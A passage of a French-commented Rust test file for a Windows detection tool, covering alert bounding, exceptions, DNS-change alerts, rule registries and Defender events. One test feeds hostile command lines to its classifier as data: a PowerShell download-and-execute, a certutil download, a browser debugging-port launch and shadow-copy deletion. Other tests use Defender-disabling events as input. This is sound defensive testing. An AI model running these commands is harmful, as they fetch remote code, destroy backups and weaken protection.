    assert!(crate::apprentissage::signal_fort(&a), "témoin : signal fort sur le texte entier");
    // La technique est celle posée par le producteur (type d'entrée : clé Run), plus des mots du texte (point 1 de la revue du 2026-11-22)
    let mitre = a.mitre.clone();
    assert!(mitre.contains("T1547.001"), "témoin : technique de la persistance ({mitre})");
    borner_alerte(&mut a);
    assert!(a.raisons.contains(remarque), "remarque coupée par le bornage : {}", a.raisons);
    assert_eq!(a.mitre, mitre);
}

/// Relecture de #72, D7 : un fichier mis de côté compte comme historique (pas de nouvel apprentissage)
#[test]
fn phase3_historique_mis_de_cote_compte() {
    use crate::commun::historique_alertes_existe;
    let n = |v: &[&str]| v.iter().map(|s| s.to_string()).collect::<Vec<_>>();
    assert!(historique_alertes_existe(&n(&["config.json", "alertes.json"])));
    assert!(historique_alertes_existe(&n(&["alertes-trop-grand-20261025120000.json"])));
    assert!(historique_alertes_existe(&n(&["Alertes-illisible-20261025120000-1.JSON"])));
    assert!(!historique_alertes_existe(&n(&["config.json", "apprentissage.json", "alertes.json.tmp", "incidents.json"])));
    assert!(include_str!("apprentissage.rs").contains("commun::historique_alertes_existe(&commun::noms_du_dossier())"));
}

/// Audit de sécurité de #72, S72-10 : une exception posée sur une alerte bornée vise le comportement entier. Avant :
/// l'exception portait la signature de l'alerte bornée ; le programme légitime au chemin long n'y correspondait jamais,
/// et un programme posé au chemin borné littéral (« début … fin ») en héritait
#[test]
fn phase3_exception_sur_alerte_bornee() {
    use crate::apprentissage::{decider, signature_avec, Exception};
    use crate::commun::{borner_alerte, empreinte_signature, Alerte};
    use std::collections::BTreeSet;
    let chemin = format!(r"C:\Outils\{}\outil.exe", "a".repeat(700));
    let entiere = Alerte { niveau: "Alerte".into(), chemin: chemin.clone(), destination: "203.0.113.9".into(), raisons: "connexion suspecte".into(), ..Default::default() };
    let sig = signature_avec(&entiere, "");
    let mut bornee = entiere.clone();
    borner_alerte(&mut bornee);
    let sig_bornee = signature_avec(&bornee, "");
    assert_ne!(sig, sig_bornee, "témoin : le bornage change la signature");
    // Exception posée depuis l'alerte enregistrée : par son empreinte (texte entier)
    let exc = vec![Exception { signature: empreinte_signature(&sig), description: String::new(), date: String::new() }];
    let vide = BTreeSet::new();
    assert!(decider("Alerte", &sig, false, &vide, &exc).is_some(), "le programme légitime n'est pas couvert par son exception");
    assert!(decider("Alerte", &sig_bornee, false, &vide, &exc).is_none(), "un programme au chemin borné hérite de l'exception");
    // Ancien format (signature en clair) toujours reconnu
    let ancienne = vec![Exception { signature: sig.clone(), description: String::new(), date: String::new() }];
    assert!(decider("Alerte", &sig, false, &vide, &ancienne).is_some());
    // Comportement appris : par empreinte (R7 : apprentissage.json borné), ancien format reconnu
    let appris: BTreeSet<String> = [empreinte_signature(&sig)].into();
    assert!(decider("Alerte", &sig, false, &appris, &[]).is_some());
    assert!(empreinte_signature(&sig).len() == 71 && empreinte_signature(&sig).starts_with("sha256:"));
    // Le moniteur pose l'empreinte sur le texte entier, avant le bornage ; l'exception la reprend
    let m = include_str!("moniteur.rs");
    let d = m.find("fn ajouter_alerte_brute").unwrap();
    // Fenêtre élargie (PR 3.3c : collecte d'origine posée avant le bornage)
    let corps = &m[d..d + 1400];
    let (calcul, filtre, pose, borne) = (corps.find("commun::empreinte_signature(").expect("empreinte"), corps.find("apprentissage::filtrer(&mut a)").unwrap(),
        corps.find("a.signature = empreinte;").expect("empreinte jamais posée sur l'alerte (relecture de #73, D1)"), corps.find("commun::borner_alerte(&mut a)").unwrap());
    assert!(calcul < filtre && filtre < pose && pose < borne, "ordre : empreinte, filtrer, pose, bornage");
    // D2 : comportement appris mémorisé par empreinte, jamais en clair (apprentissage.json borné)
    let ap = include_str!("apprentissage.rs");
    assert!(ap.contains("e.appris.insert(commun::empreinte_signature(&sig))") && !ap.contains("e.appris.insert(sig)"), "comportement appris mémorisé en clair");
    // L'exception vise l'empreinte de l'alerte (cible_exception)
    let avec = Alerte { niveau: "Info".into(), signature: empreinte_signature(&sig), ..bornee.clone() };
    assert_eq!(crate::apprentissage::cible_exception(&avec).as_deref(), Ok(empreinte_signature(&sig).as_str()));
}

/// Audit de sécurité de #73, S73-01 et S73-02 : sans empreinte, une alerte Info ou Critique, ou une alerte dont un champ
/// de la signature a été borné, ne donne pas d'exception (sinon, la signature du texte borné couvrirait un programme posé
/// au chemin borné) ; une empreinte mal formée est refusée ; une alerte ancienne non bornée garde l'ancienne signature
#[test]
fn phase3_exception_sans_empreinte() {
    use crate::apprentissage::{cible_exception, signature_avec};
    use crate::commun::{borner_alerte, Alerte};
    let longue = Alerte { niveau: "Alerte".into(), chemin: format!(r"C:\{}\x.exe", "a".repeat(700)), destination: "203.0.113.9".into(), ..Default::default() };
    let mut bornee = longue.clone();
    borner_alerte(&mut bornee);
    assert!(cible_exception(&bornee).is_err(), "alerte bornée sans empreinte : exception acceptée");
    // Chaque champ de la signature compte, pas seulement le chemin (relecture de #73, R1)
    for champ in ["parent", "destination", "nom_dns"] {
        let mut x = Alerte { niveau: "Alerte".into(), chemin: r"C:\x.exe".into(), ..Default::default() };
        let long = "b".repeat(900);
        match champ { "parent" => x.parent = long, "destination" => x.destination = long, _ => x.nom_dns = Some(long) }
        borner_alerte(&mut x);
        assert!(cible_exception(&x).is_err(), "{champ} borné sans empreinte : exception acceptée");
    }
    for niveau in ["Info", "Critique"] {
        assert!(cible_exception(&Alerte { niveau: niveau.into(), chemin: r"C:\x.exe".into(), ..Default::default() }).is_err(), "{niveau}");
    }
    let courte = Alerte { niveau: "Alerte".into(), chemin: r"C:\Outils\x.exe".into(), destination: "203.0.113.9".into(), ..Default::default() };
    assert_eq!(cible_exception(&courte), Ok(signature_avec(&courte, &crate::apprentissage::editeur_pour_test(&courte.chemin))));
    for mauvaise in ["sha256:XYZ", "md5:00", "sha256:0123", &format!("sha256:{}|x", "a".repeat(64))] {
        assert!(cible_exception(&Alerte { niveau: "Alerte".into(), signature: mauvaise.to_string(), ..Default::default() }).is_err(), "{mauvaise}");
    }
}

/// Audit de sécurité de #72, S72-11 : la borne de taille vaut pour TOUS les champs, même remplis de caractères de
/// 4 octets (1000 alertes sous TAILLE_MAX_ALERTES)
#[test]
fn phase3_alerte_bornee_pire_cas() {
    use crate::commun::{borner_alerte, Alerte, TAILLE_MAX_ALERTES};
    let x: String = "\u{10FFFF}".repeat(5000);
    let mut a = Alerte { id: x.clone(), heure: x.clone(), niveau: x.clone(), processus: x.clone(), chemin: x.clone(), destination: x.clone(),
        ip: Some(x.clone()), nom_dns: Some(x.clone()), raisons: x.clone(), mitre: x.clone(), conseil: x.clone(), parent: x.clone(),
        regle: x.clone(), collecte: x.clone(), signature: x.clone(), heure_utc: x.clone(), entite: x.clone(), comportement: x.clone(), port: 65535, score: i32::MIN, pid: Some(u32::MAX), modele: u32::MAX,
        seq: u64::MAX };
    borner_alerte(&mut a);
    let octets = serde_json::to_vec(&a).unwrap().len();
    assert!(octets < 16 * 1024 && octets * 1000 < TAILLE_MAX_ALERTES as usize, "pire cas : {octets} octets par alerte (promis : moins de 16 Ko)");
}

// ---------------------------------------------------------------- phase 7, PR 7.1 : DNS-002

fn carte_dns(id: &str, type_carte: u32, passerelle: &str, dns: &[&str], statique: bool) -> crate::dns_surveillance::CarteDns {
    crate::dns_surveillance::CarteDns {
        id: id.into(), nom: format!("carte {id}"), type_carte,
        passerelles: if passerelle.is_empty() { vec![] } else { vec![passerelle.into()] },
        dns: dns.iter().map(|s| s.to_string()).collect(), statique, materielle: true,
    }
}

fn alertes_dns(c: &[crate::dns_surveillance::Constat]) -> Vec<&crate::commun::Alerte> {
    c.iter().filter_map(|x| if let crate::dns_surveillance::Constat::Alerte(a) = x { Some(a) } else { None }).collect()
}

/// DNS-002, positif : serveur statique changé sur une carte physique (Ethernet, Wi-Fi), même passerelle : alerte
#[test]
fn dns002_statique_change_meme_reseau() {
    for t in [6, 71] {
        let avant = [carte_dns("{A}", t, "192.0.2.1", &["192.0.2.53"], false)];
        let apres = [carte_dns("{A}", t, "192.0.2.1", &["198.51.100.7"], true)];
        let c = crate::dns_surveillance::changements_dns(&avant, &apres, &[]);
        let a = alertes_dns(&c);
        assert_eq!(a.len(), 1, "type {t}");
        assert_eq!(a[0].regle, "DNS-002");
        assert_eq!(a[0].niveau, "Alerte");
        assert!(a[0].raisons.contains("192.0.2.53 → 198.51.100.7"), "{}", a[0].raisons);
    }
}

/// DNS-002, négatifs : changement de réseau (autre passerelle), DHCP sur le même réseau, carte virtuelle ou VPN,
/// carte nouvelle ou disparue, DNS inchangé : événement au plus, jamais d'alerte
#[test]
fn dns002_changement_de_reseau_sans_alerte() {
    let avant = [carte_dns("{A}", 71, "192.0.2.1", &["192.0.2.53"], true)];
    // Nouveau réseau, DNS donné par son DHCP (un DNS statique qui change alerte, même avec une autre passerelle)
    let reseau = [carte_dns("{A}", 71, "203.0.113.1", &["203.0.113.53"], false)];
    let c = crate::dns_surveillance::changements_dns(&avant, &reseau, &[]);
    assert!(alertes_dns(&c).is_empty());
    assert_eq!(c.len(), 1, "un événement");
    let dhcp = [carte_dns("{A}", 6, "192.0.2.1", &["192.0.2.54"], false)];
    let c = crate::dns_surveillance::changements_dns(&[carte_dns("{A}", 6, "192.0.2.1", &["192.0.2.53"], false)], &dhcp, &[]);
    assert!(alertes_dns(&c).is_empty() && c.len() == 1, "DHCP, même réseau : événement");
    let meme = crate::dns_surveillance::changements_dns(&avant, &avant, &[]);
    assert!(meme.is_empty(), "DNS inchangé : rien");
    let nouvelle = crate::dns_surveillance::changements_dns(&avant, &[avant[0].clone(), carte_dns("{B}", 6, "192.0.2.1", &["198.51.100.7"], true)], &[]);
    assert!(nouvelle.is_empty(), "carte nouvelle : rien");
    assert!(crate::dns_surveillance::changements_dns(&avant, &[], &[]).is_empty(), "carte disparue : rien");
}

#[test]
fn dns002_carte_vpn_sans_alerte() {
    for t in [131, 23, 53, 24] {
        let avant = [carte_dns("{V}", t, "", &["10.0.0.1"], true)];
        let apres = [carte_dns("{V}", t, "", &["10.8.0.1"], true)];
        let c = crate::dns_surveillance::changements_dns(&avant, &apres, &[]);
        assert!(alertes_dns(&c).is_empty(), "type {t}");
        assert_eq!(c.len(), 1, "type {t} : événement");
    }
    assert!(!crate::dns_surveillance::physique(131) && crate::dns_surveillance::physique(6) && crate::dns_surveillance::physique(71));
}

/// Serveur statique changé en même temps qu'une passerelle : alerte quand même, la passerelle citée (audit de #159, S159-01)
#[test]
fn dns002_statique_change_avec_passerelle() {
    let avant = [carte_dns("{A}", 6, "192.0.2.1", &["192.0.2.53"], false)];
    let apres = [carte_dns("{A}", 6, "192.0.2.254", &["198.51.100.7"], true)];
    let c = crate::dns_surveillance::changements_dns(&avant, &apres, &[]);
    let a = alertes_dns(&c);
    assert_eq!(a.len(), 1);
    assert!(a[0].raisons.contains("passerelle changée au même moment : 192.0.2.1 → 192.0.2.254"), "{}", a[0].raisons);
}

/// DNS-002 jamais appris ni adouci par l'apprentissage ; une exception ne couvre que le jeu de serveurs de l'alerte
/// (relecture de #159, constat 1)
#[test]
fn dns002_jamais_appris_exception_par_serveurs() {
    let avant = [carte_dns("{A}", 6, "192.0.2.1", &["192.0.2.53"], false)];
    let vers = |dns: &[&str]| {
        let c = crate::dns_surveillance::changements_dns(&avant, &[carte_dns("{A}", 6, "192.0.2.1", dns, true)], &[]);
        match c.into_iter().next() { Some(crate::dns_surveillance::Constat::Alerte(a)) => a, _ => panic!("alerte attendue") }
    };
    let (a1, a2) = (vers(&["198.51.100.7"]), vers(&["203.0.113.9"]));
    assert!(crate::apprentissage::signal_fort(&a1), "jamais appris");
    assert_ne!(crate::apprentissage::signature(&a1), crate::apprentissage::signature(&a2), "une exception par jeu de serveurs");
    assert!(a1.destination.contains("198.51.100.7"), "{}", a1.destination);
}

/// Lecture impossible : collecte ConfigDns indisponible, jamais « aucun changement » ; DNS-002 couverte par ConfigDns
#[test]
fn dns002_lecture_impossible_collecte_indisponible() {
    use crate::collectes::Collecte;
    assert_eq!(crate::collectes::besoins("DNS-002"), &[&[Collecte::ConfigDns][..]]);
    let m = include_str!("moniteur.rs").replace("\r\n", "\n");
    assert!(m.contains("Err(e) => collectes::echec(Collecte::ConfigDns, &e),"), "échec noté");
    assert!(m.contains("collectes::succes(Collecte::ConfigDns);"), "succès noté");
    // Premier relevé : référence sans alerte ; jamais de remise en place (lecture seule)
    let d = include_str!("dns_surveillance.rs");
    assert!(m.contains("if let Some(avant) = &precedent {"));
    for interdit in ["SetInterfaceDnsSettings", "set_value", "SetAdapter", "netsh"] {
        assert!(!d.contains(interdit), "lecture seule : {interdit}");
    }
}

/// Phase 3.2 : registre des règles : identifiants uniques et bien formés, titres non vides ; le registre et
/// docs/detection/regles.md listent exactement les mêmes identifiants (COR-R8 : numéro non attribué, absent du registre)
#[test]
fn phase3_registre_identifiants_et_documentation() {
    use crate::regles::{identifiant_valide, regle, REGLES};
    let mut vus = std::collections::BTreeSet::new();
    for r in REGLES {
        assert!(identifiant_valide(r.id), "identifiant mal formé : {}", r.id);
        assert!(!r.titre.is_empty(), "titre vide : {}", r.id);
        assert!(vus.insert(r.id), "identifiant en double : {}", r.id);
        assert!(regle(r.id).is_some());
    }
    for mauvais in ["RES-1", "res-001", "COR-8x", "EXP-XYZ-001", "DEF-0010", "", "COR-R"] {
        assert!(!identifiant_valide(mauvais), "{mauvais}");
    }
    // Identifiants de la documentation : titres de fiche (« ### ID : ») et première colonne des tableaux (« | ID | »)
    let doc = include_str!("../../docs/detection/regles.md");
    let mut documentes = std::collections::BTreeSet::new();
    for l in doc.lines() {
        let id = if let Some(t) = l.strip_prefix("### ") { t.split(" : ").next() } else if let Some(t) = l.strip_prefix("| ") { t.split(" |").next() } else { None };
        if let Some(id) = id.map(str::trim) {
            if identifiant_valide(id) && !l.contains("Numéro non attribué") {
                documentes.insert(id.to_string());
            }
        }
    }
    let registre: std::collections::BTreeSet<String> = REGLES.iter().map(|r| r.id.to_string()).collect();
    assert_eq!(registre, documentes, "registre et docs/detection/regles.md diffèrent");
    assert!(regle("COR-R8").is_none(), "COR-R8 : numéro non attribué");
}

/// Phase 3.2 : chaque producteur d'alertes pose sa règle. Contrôle du source : chaque littéral « Alerte { » des modules
/// de détection contient « regle: » (sauf l'aide générique d'un module, dont l'appelant passe la règle) ; puis des cas
/// exécutés : Defender (événements et état WMI), processus (motif → règle, la plus forte d'abord)
#[test]
fn phase3_chaque_producteur_pose_sa_regle() {
    let sources = [
        ("baseline", include_str!("baseline.rs")), ("canal", include_str!("canal.rs")), ("chaines", include_str!("chaines.rs")),
        ("defender", include_str!("defender.rs")), ("dpi", include_str!("dpi.rs")), ("hygiene", include_str!("hygiene.rs")),
        ("ids", include_str!("ids.rs")), ("moniteur", include_str!("moniteur.rs")), ("ndr", include_str!("ndr.rs")),
        ("parefeu", include_str!("parefeu.rs")), ("persistance", include_str!("persistance.rs")), ("processus", include_str!("processus.rs")),
        ("protection", include_str!("protection.rs")), ("sante", include_str!("sante.rs")), ("siem", include_str!("siem.rs")), ("surveillances", include_str!("surveillances.rs")),
        ("vol_donnees", include_str!("vol_donnees.rs")),
    ];
    for (nom, s) in sources {
        for (i, _) in s.match_indices("Alerte {") {
            let avant = &s[..i];
            if avant.ends_with("struct ") || avant.ends_with("for ") || avant.trim_end().ends_with("->") {
                continue;
            }
            let fin = s[i..].find("..Default::default()").map(|f| i + f).unwrap_or(s.len());
            assert!(s[i..fin].contains("regle:"), "{nom}.rs : alerte sans règle à l'octet {i}");
        }
    }
    // Defender : événements du journal et écarts de l'état WMI
    let xml = |id: u32, extra: &str| format!("<Event><System><EventID>{id}</EventID></System><EventData>{extra}</EventData></Event>");
    let d = |n: &str, v: &str| format!("<Data Name='{n}'>{v}</Data>");
    let cas = [
        (1116, String::new(), "DEF-001"), (1117, String::new(), "DEF-002"), (5001, String::new(), "DEF-003"), (5012, String::new(), "DEF-004"),
        (5007, d("New Value", r"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\x = 0x0"), "DEF-005"),
        (5007, d("New Value", r"HKLM\SOFTWARE\Microsoft\Windows Defender\Real-Time Protection\DisableRealtimeMonitoring = 0x1"), "DEF-006"),
        (1121, String::new(), "DEF-007"), (1122, String::new(), "DEF-007"), (1123, String::new(), "DEF-008"), (1124, String::new(), "DEF-008"),
        (1125, String::new(), "DEF-009"), (1126, String::new(), "DEF-009"),
    ];
    for (id, extra, attendu) in cas {
        let a = crate::defender::traduire(&xml(id, &extra)).unwrap_or_else(|| panic!("événement {id} non traduit"));
        assert_eq!(a.regle, attendu, "événement {id}");
    }
    let avant = crate::defender::EtatDefender { disponible: true, temps_reel: true, protection_falsification: true, antivirus: true, ..Default::default() };
    let apres = crate::defender::EtatDefender { disponible: true, ..Default::default() };
    let r: Vec<String> = crate::defender::ecarts(&avant, &apres).into_iter().map(|a| a.regle).collect();
    assert_eq!(r, ["DEF-010", "DEF-011", "DEF-012"]);
    // Processus : la plus forte d'abord (document → interpréteur avant le motif de la ligne de commande)
    use crate::processus::regle_retenue;
    assert_eq!(regle_retenue(true, &["PRC-002"]), "PRC-001");
    assert_eq!(regle_retenue(false, &["PRC-005"]), "PRC-005");
    assert_eq!(regle_retenue(true, &[]), "PRC-001");
    assert_eq!(regle_retenue(false, &["PRC-002", "PRC-005"]), "PRC-005", "PR 3.7 : la plus forte, pas la première");
    assert_eq!(regle_retenue(false, &["PRC-002", "PRC-003"]), "PRC-002");
    assert_eq!(regle_retenue(false, &[]), "");
    // Persistance : nouveau ou modifié
    let e = crate::commun::EntreeDemarrage::default();
    assert_eq!(crate::persistance::alerter(&e, "NOUVEAU démarrage automatique").regle, "PER-001");
    assert_eq!(crate::persistance::alerter(&e, "démarrage automatique MODIFIÉ (avant : x)").regle, "PER-002");
    // Pare-feu : toutes les règles supprimées par un autre auteur que Windows (SYS-003) ; règle ouverte en entrée (SYS-002)
    let pf = |id: u32, extra: &str| format!("<Event><System><EventID>{id}</EventID></System><EventData><Data Name='RuleName'>r</Data><Data Name='ModifyingApplication'>C:\\x\\outil.exe</Data>{extra}</EventData></Event>");
    let toutes = crate::parefeu::traduire(&pf(2059, ""), &|_| String::new()).and_then(|(_, a)| a).expect("alerte « toutes supprimées »");
    assert_eq!(toutes.regle, "SYS-003");
    let ouverte = crate::parefeu::traduire(&pf(2004, "<Data Name='Direction'>1</Data><Data Name='Action'>3</Data>"), &|_| String::new()).and_then(|(_, a)| a).expect("alerte règle entrante");
    assert_eq!(ouverte.regle, "SYS-002");
    // SIEM : R<n> → COR-R<n>, numéro non attribué → vide
    assert_eq!(crate::siem::regle_correlation("R1"), "COR-R1");
    assert_eq!(crate::siem::regle_correlation("R3b"), "COR-R3b");
    assert_eq!(crate::siem::regle_correlation("R8"), "");
    // Processus : motif de la ligne de commande → règle
    for (ligne, attendu) in [("powershell -c iex (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a')", "PRC-002"),
                             ("certutil -urlcache -f http://203.0.113.5/a a.exe", "PRC-003"),
                             ("chrome.exe --remote-debugging-port=9222", "PRC-004"), ("vssadmin delete shadows /all", "PRC-005")] {
        assert_eq!(crate::processus::suspicion_regle(ligne).map(|(_, id)| id), Some(attendu), "{ligne}");
    }
}

/// Phase 3.2 : les événements du SIEM portent le modèle (posé à l'enregistrement) et la règle de l'alerte d'origine ;
/// une ligne NDJSON d'avant la phase 3 se relit, avec le modèle 0
#[test]
fn phase3_evenement_siem_modele_et_regle() {
    use crate::siem::{evenement_de_alerte, Evenement};
    let e = evenement_de_alerte(&crate::commun::Alerte { regle: "DEF-005".into(), niveau: "Critique".into(), ..Default::default() });
    assert_eq!(e.regle, "DEF-005");
    let ancienne: Evenement = serde_json::from_str(r#"{"Heure":"2026-10-20 10:00:00","Source":"alerte","Type":"detection","Niveau":"Info","Message":"m"}"#).unwrap();
    assert!(ancienne.modele == 0 && ancienne.regle.is_empty());
    // Posé par `preparer`, par lequel passe `enregistrer` : comportement, puis contrôle de ce passage
    assert!(crate::commun::MODELE_ALERTE != 0);
    assert_eq!(crate::siem::preparer(ancienne).modele, crate::commun::MODELE_ALERTE, "modèle non posé à l'enregistrement");
    let s = include_str!("siem.rs");
    let d = s.find("pub fn enregistrer(").unwrap();
    assert!(s[d..].split("\n}").next().unwrap_or("").contains("preparer(e)"), "enregistrer ne passe plus par preparer");
}

/// Phase 3.3 : une collecte active muette plus de trois intervalles devient indisponible ; une source à événements
/// (intervalle 0) ne l'est pas par son silence ; les notes « indisponible » et « désactivée » gardent leur raison
#[test]
fn phase3_collecte_muette_devient_indisponible() {
    use crate::collectes::{evaluer, EtatPublie, Note};
    let s = 10_000_000u64; // une seconde en FILETIME
    let t = 1_000_000 * s;
    assert_eq!(evaluer(Note::Active, "", t - 90 * s, 30, t), EtatPublie::Active);
    assert!(matches!(evaluer(Note::Active, "", t - 91 * s, 30, t), EtatPublie::Indisponible(_)));
    assert!(matches!(evaluer(Note::Partielle, "p", t - 91 * s, 30, t), EtatPublie::Indisponible(_)));
    assert_eq!(evaluer(Note::Partielle, "p", t - 10 * s, 30, t), EtatPublie::Partielle("p".into()));
    assert_eq!(evaluer(Note::Partielle, "p", 0, 0, t), EtatPublie::Partielle("p".into()));
    assert_eq!(evaluer(Note::Inconnue, "", 0, 30, t), EtatPublie::Inconnue);
    assert_eq!(evaluer(Note::Indisponible, "r", t, 30, t), EtatPublie::Indisponible("r".into()));
    assert_eq!(evaluer(Note::Desactivee, "d", 0, 30, t), EtatPublie::Desactivee("d".into()));
    // Horloge reculée : pas de dépassement, la collecte reste active
    assert_eq!(evaluer(Note::Active, "", t + 100 * s, 30, t), EtatPublie::Active);
}

/// Phase 3.3 : « Inconnue » (jamais lue) ne vaut jamais « rien de suspect » ; ET de OU : une source active suffit
/// dans un groupe, une source partielle seule rend la règle dégradée, une source désactivée ne couvre rien
#[test]
fn phase3_collecte_inconnue_ne_vaut_pas_rien_de_suspect() {
    use crate::collectes::{couverture, Collecte::*, Couverture, EtatPublie};
    let actives = |liste: &'static [crate::collectes::Collecte]| move |c| if liste.contains(&c) { EtatPublie::Active } else { EtatPublie::Inconnue };
    assert_eq!(couverture(&[&[Connexions]], &|_| EtatPublie::Inconnue), Couverture::Indisponible);
    assert_eq!(couverture(&[&[Connexions]], &actives(&[Connexions])), Couverture::Assuree);
    assert_eq!(couverture(&[&[Connexions], &[ListesMenaces]], &actives(&[Connexions])), Couverture::Indisponible);
    assert_eq!(couverture(&[&[JournalDns, Sysmon]], &actives(&[Sysmon])), Couverture::Assuree);
    assert_eq!(couverture(&[&[Sysmon, WmiProcessus]], &|c| match c {
        WmiProcessus => EtatPublie::Partielle("p".into()),
        _ => EtatPublie::Desactivee("d".into()),
    }), Couverture::Degradee);
    assert_eq!(couverture(&[&[Sysmon]], &|_| EtatPublie::Desactivee("d".into())), Couverture::Indisponible);
    assert_eq!(couverture(&[&[Sysmon]], &|_| EtatPublie::Indisponible("r".into())), Couverture::Indisponible);
    assert_eq!(couverture(&[], &|_| EtatPublie::Inconnue), Couverture::Assuree);
}

/// Phase 3.3 : chaque règle du registre a sa télémétrie, sauf celles qui ne lisent aucune collecte suivie (liste
/// fermée : une règle nouvelle sans correspondance fait échouer le test) ; règles de la documentation : DNS-001 suit
/// le journal DNS ou Sysmon et les listes de domaines, PIL-001 la liste LOLDrivers
#[test]
fn phase3_chaque_regle_a_sa_telemetrie() {
    use crate::collectes::{besoins, Collecte::*};
    let sans = ["RES-004", "SYS-001", "VIE-003", "COR-R6", "INT-001", "INT-002", "INT-003", "SAN-001", "SAN-002", "SAN-003", "SAN-004", "SAN-012", "SAN-013", "SAN-014", "REP-001", "REP-002", "REP-003", "REP-004"];
    for r in crate::regles::REGLES {
        assert_eq!(besoins(r.id).is_empty(), sans.contains(&r.id), "{}", r.id);
    }
    assert!(besoins("XYZ-001").is_empty());
    assert_eq!(besoins("DNS-001"), &[&[JournalDns, Sysmon][..], &[ListesDomaines][..]]);
    assert_eq!(besoins("PIL-001"), &[&[Loldrivers][..]]);
    assert_eq!(besoins("RES-001"), &[&[Connexions][..], &[ListesMenaces][..]]);
    // Identifiants publiés : uniques
    let ids: std::collections::BTreeSet<&str> = crate::collectes::TOUTES.iter().map(|c| c.id()).collect();
    assert_eq!(ids.len(), crate::collectes::TOUTES.len());
}

/// Phase 3.3 : notes de l'état global et publication ; la raison publiée ne porte aucun nom de compte, aucun caractère
/// de contrôle, et 200 caractères au plus. (CaptureReseauLocal : notée seulement par le fil de capture, absent des tests.)
#[test]
fn phase3_collecte_notes_et_publication() {
    use crate::collectes::{self, Collecte};
    let ligne = |id: &str| collectes::publier().0.into_iter().find(|e| e.id == id).unwrap();
    assert_eq!(ligne("CaptureReseauLocal").etat, "Inconnue");
    assert!(collectes::publier().1.contains(&"EXP-NDR-001".to_string()), "collecte inconnue : règle sans collecte");
    collectes::echec(Collecte::CaptureReseauLocal, "lecture de C:\\Users\\Quelquun\\x impossible\nsuite");
    let e = ligne("CaptureReseauLocal");
    assert_eq!(e.etat, "Indisponible");
    assert!(!e.raison.contains("Quelquun") && e.raison.contains("%USERPROFILE%") && !e.raison.contains('\n'), "{}", e.raison);
    assert!(!e.depuis.is_empty() && e.dernier_succes.is_empty());
    collectes::succes(Collecte::CaptureReseauLocal);
    let e = ligne("CaptureReseauLocal");
    assert!(e.etat == "Active" && e.raison.is_empty() && !e.dernier_succes.is_empty());
    assert!(!collectes::publier().1.contains(&"EXP-NDR-001".to_string()));
    collectes::desactivee(Collecte::CaptureReseauLocal, &"x".repeat(500));
    let e = ligne("CaptureReseauLocal");
    assert!(e.etat == "Desactivee" && e.raison.chars().count() == 200);
    // Masquage de tout chemin de profil : nom avec espace, barres obliques, préfixes \\?\ et \Device\…
    for (texte, nom) in [(r"lecture de C:\Users\Jean Dupont\AppData impossible", "Dupont"), ("C:/Users/Quelquun/x", "Quelquun"),
                         (r"\\?\C:\Users\Autre\x", "Autre"), (r"\Device\HarddiskVolume3\Users\Encore\x", "Encore"),
                         (r"fin c:\users\Dernier", "Dernier"), (r"\\poste\c$\Users\Partage\x", "Partage")] {
        let b = collectes::borner(texte);
        assert!(!b.contains(nom) && b.contains("%USERPROFILE%"), "{texte} → {b}");
    }
    assert_eq!(collectes::borner(r"journal Microsoft-Windows-DNS-Client/Operational illisible"), r"journal Microsoft-Windows-DNS-Client/Operational illisible");
}

/// Phase 3.3b : lecture récente : moins de trois intervalles depuis le dernier succès ; jamais lue : non
#[test]
fn phase3_lue_dans_le_delai() {
    use crate::collectes::lue_dans_le_delai;
    let s = 10_000_000u64;
    assert!(lue_dans_le_delai(1000 * s, 30, 1090 * s));
    assert!(!lue_dans_le_delai(1000 * s, 30, 1091 * s));
    assert!(!lue_dans_le_delai(0, 30, 10 * s), "jamais lue");
}

/// Phase 3.3d : cause d'une règle sans collecte : le premier groupe de besoins sans source lue (ni active ni partielle) ;
/// aucune cause pour une règle couverte ; la publication porte une cause par règle sans collecte
#[test]
fn phase3_cause_sans_collecte() {
    use crate::collectes::{besoins, groupe_non_couvert, Collecte::*, EtatPublie};
    let actives = |liste: &'static [crate::collectes::Collecte]| move |c| if liste.contains(&c) { EtatPublie::Active } else { EtatPublie::Indisponible("r".into()) };
    assert_eq!(groupe_non_couvert(besoins("DNS-001"), &actives(&[])), Some(&[JournalDns, Sysmon][..]));
    assert_eq!(groupe_non_couvert(besoins("DNS-001"), &actives(&[Sysmon])), Some(&[ListesDomaines][..]));
    assert_eq!(groupe_non_couvert(besoins("DNS-001"), &actives(&[Sysmon, ListesDomaines])), None);
    assert_eq!(groupe_non_couvert(besoins("PRC-002"), &|c| if c == WmiProcessus { EtatPublie::Partielle("p".into()) } else { EtatPublie::Desactivee("d".into()) }), None, "partielle : couverte (dégradée)");
    assert_eq!(groupe_non_couvert(besoins("INT-001"), &actives(&[])), None);
    let (_, sans, _, causes) = crate::collectes::publier();
    assert_eq!(sans.len(), causes.len(), "une cause par règle sans collecte");
    assert!(sans.iter().zip(&causes).all(|(r, c)| *r == c.regle && !c.collectes.is_empty()));
}

/// Phase 3.3b : lecture sur plusieurs éléments (dossiers audités, réglages de la baseline) : rien à lire, désactivée ;
/// rien de lu, indisponible ; une partie, partielle
#[test]
fn phase3_decision_comptes() {
    use crate::collectes::{decision_comptes, Note};
    assert_eq!(decision_comptes(0, 0), Note::Desactivee);
    assert_eq!(decision_comptes(0, 3), Note::Indisponible);
    assert_eq!(decision_comptes(2, 1), Note::Partielle);
    assert_eq!(decision_comptes(5, 0), Note::Active);
}

/// Phase 3.3b : un événement qui fait toujours échouer la lecture ne bloque pas le suivi sans fin : après
/// LIMITE_BLOCAGE tours sans progrès, l'intervalle est sauté (et le saut est signalé) ; un progrès remet le compte à zéro
#[test]
fn phase3_journal_bloque_saute() {
    use crate::evenements::{apres_blocage, Blocage, Lecture, LIMITE_BLOCAGE};
    let zero = Blocage::default();
    let b = |sans_progres, pas| Blocage { sans_progres, pas };
    assert_eq!(apres_blocage(10, 20, 20, Lecture::Complete, b(7, 4)), (20, zero, 0));
    assert_eq!(apres_blocage(10, 15, 20, Lecture::Erreur, b(7, 4)), (15, zero, 0), "progrès : blocage remis à zéro");
    assert_eq!(apres_blocage(10, 12, 20, Lecture::Delai, b(40, 1)), (12, zero, 0), "délai avec progrès : remis à zéro");
    assert_eq!(apres_blocage(10, 10, 20, Lecture::Erreur, zero), (10, b(1, 1), 0));
    // Délai dépassé (journal inondé) : compté, jamais sauté, même au-delà de la limite (la collecte passe alors
    // « Indisponible ») ; délais et erreurs mêlés comptent ensemble (une alternance finit aussi par agir)
